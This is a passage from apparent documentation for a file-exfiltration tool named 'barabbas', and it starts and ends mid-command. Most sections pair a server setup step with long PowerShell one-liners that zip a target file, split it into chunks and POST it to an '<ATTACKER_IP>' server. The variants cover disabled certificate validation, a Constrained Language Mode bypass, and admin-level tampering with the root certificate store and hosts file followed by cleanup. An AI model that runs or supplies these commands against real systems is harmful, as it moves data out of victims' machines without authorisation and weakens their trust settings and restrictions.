$curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip, $curr_dir\cert.pem; $hosts=Get-Content $hostsfile; $hosts[0..($hosts.count - 3)] > $hostsfile; Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Subject -match $hostname} | Remove-Item -Force
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-webrequest_https_authn_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-webrequest_https_authn_check_2.jpg">
</p>

### HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $URI="https://$IP`:$PORT/"; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); $headers=@{'Authorization'="Basic $b64_enc_up"}; [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Headers $headers -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-webrequest_https_authn_no_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-webrequest_https_authn_no_check_2.jpg">
</p>

### HTTPS; no authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$IP`:$PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $curr_dir\cert.pem; echo ''; Write-Host ("SHA256 Fingerprint=" + $([System.BitConverter]::ToString($cert.GetCertHash("SHA256")))); Write-Host ("   Issuer: " + $cert.Issuer); echo "   Validity"; Write-Host ("      Not Before: " + $cert.GetEffectiveDateString()); Write-Host ("      Not After : " + $cert.GetExpirationDateString()); Write-Host ("   Subject: " + $cert.Subject); $hostname=($cert.Issuer.Split(',')[0]).Substring(3); certutil.exe -addstore "Root" "$curr_dir\cert.pem" > $null; $URI="https://$hostname`:$PORT/"; $hostsfile='C:\Windows\System32\drivers\etc\hosts'; Add-Content $hostsfile "`n$IP $hostname"; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip, $curr_dir\cert.pem; $hosts=Get-Content $hostsfile; $hosts[0..($hosts.count - 3)] > $hostsfile; Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Subject -match $hostname} | Remove-Item -Force
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI="https://$IP`:$PORT/"; $curr_dir=$pwd; [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $URI="http://$IP`:$PORT/"; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); $headers=@{'Authorization'="Basic $b64_enc_up"}; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Headers $headers -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI="http://$IP`:$PORT/"; $curr_dir=$pwd; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; no authentication - **works with CLM**

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI = "http://$IP`:$PORT/"; $curr_dir=$pwd; "--4a39c46b-6e4f-4633-85de-2c384ff84f27`nContent-Disposition: form-data; name=`"file`"; filename=`"$TARGET_FILE`"`nContent-Type: application/octet-stream" | Out-File -FilePath $curr_dir\body_file_prefix; "--4a39c46b-6e4f-4633-85de-2c384ff84f27--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $curr_dir\$TARGET_FILE, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=4a39c46b-6e4f-4633-85de-2c384ff84f27" -UseBasicParsing); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; Remove-Item $curr_dir\body_file_postfix, $curr_dir\body_file_prefix, $curr_dir\test_body; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-webrequest_http_no_authn_clm_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-webrequest_http_no_authn_clm_2.jpg">
</p>

## ```System.Net.WebClient```

### HTTPS; authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$IP`:$PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $curr_dir\cert.pem; echo ''; Write-Host ("SHA256 Fingerprint=" + $([System.BitConverter]::ToString($cert.GetCertHash("SHA256")))); Write-Host ("   Issuer: " + $cert.Issuer); echo "   Validity"; Write-Host ("      Not Before: " + $cert.GetEffectiveDateString()); Write-Host ("      Not After : " + $cert.GetExpirationDateString()); Write-Host ("   Subject: " + $cert.Subject); $hostname=($cert.Issuer.Split(',')[0]).Substring(3); certutil.exe -addstore "Root" "$curr_dir\cert.pem" > $null; $URI="https://$hostname`:$PORT/"; $hostsfile='C:\Windows\System32\drivers\etc\hosts'; Add-Content $hostsfile "`n$IP $hostname"; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); $webClient=(New-Object System.Net.WebClient); $webClient.Headers.Add("Authorization", "Basic $b64_enc_up"); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); $output=([System.Text.Encoding]::ASCII.GetString($webClient.UploadFile($URI, "POST", $outfile))); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip, $curr_dir\cert.pem; $hosts=Get-Content $hostsfile; $hosts[0..($hosts.count - 3)] > $hostsfile; Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Subject -match $hostname} | Remove-Item -Force
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_system-net-webclient_https_authn_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_system-net-webclient_https_authn_check_2.jpg">
</p>

### HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $URI="https://$IP`:$PORT/"; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); $webClient=(New-Object System.Net.WebClient); $webClient.Headers.Add("Authorization", "Basic $b64_enc_up"); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); $output=([System.Text.Encoding]::ASCII.GetString($webClient.UploadFile($URI, "POST", $outfile))); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_system-net-webclient_https_authn_no_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_system-net-webclient_https_authn_no_check_2.jpg">
</p>

### HTTPS; no authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$IP`:$PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $curr_dir\cert.pem; echo ''; Write-Host ("SHA256 Fingerprint=" + $([System.BitConverter]::ToString($cert.GetCertHash("SHA256")))); Write-Host ("   Issuer: " + $cert.Issuer); echo "   Validity"; Write-Host ("      Not Before: " + $cert.GetEffectiveDateString()); Write-Host ("      Not After : " + $cert.GetExpirationDateString()); Write-Host ("   Subject: " + $cert.Subject); $hostname=($cert.Issuer.Split(',')[0]).Substring(3); certutil.exe -addstore "Root" "$curr_dir\cert.pem" > $null; $URI="https://$hostname`:$PORT/"; $hostsfile='C:\Windows\System32\drivers\etc\hosts'; Add-Content $hostsfile "`n$IP $hostname"; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); $webClient=(New-Object System.Net.WebClient); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); $output=([System.Text.Encoding]::ASCII.GetString($webClient.UploadFile($URI, "POST", $outfile))); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip, $curr_dir\cert.pem; $hosts=Get-Content $hostsfile; $hosts[0..($hosts.count - 3)] > $hostsfile; Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Subject -match $hostname} | Remove-Item -Force
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI="https://$IP`:$PORT/"; $curr_dir=$pwd; [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); $webClient=(New-Object System.Net.WebClient); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); $output=([System.Text.Encoding]::ASCII.GetString($webClient.UploadFile($URI, "POST", $outfile))); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile 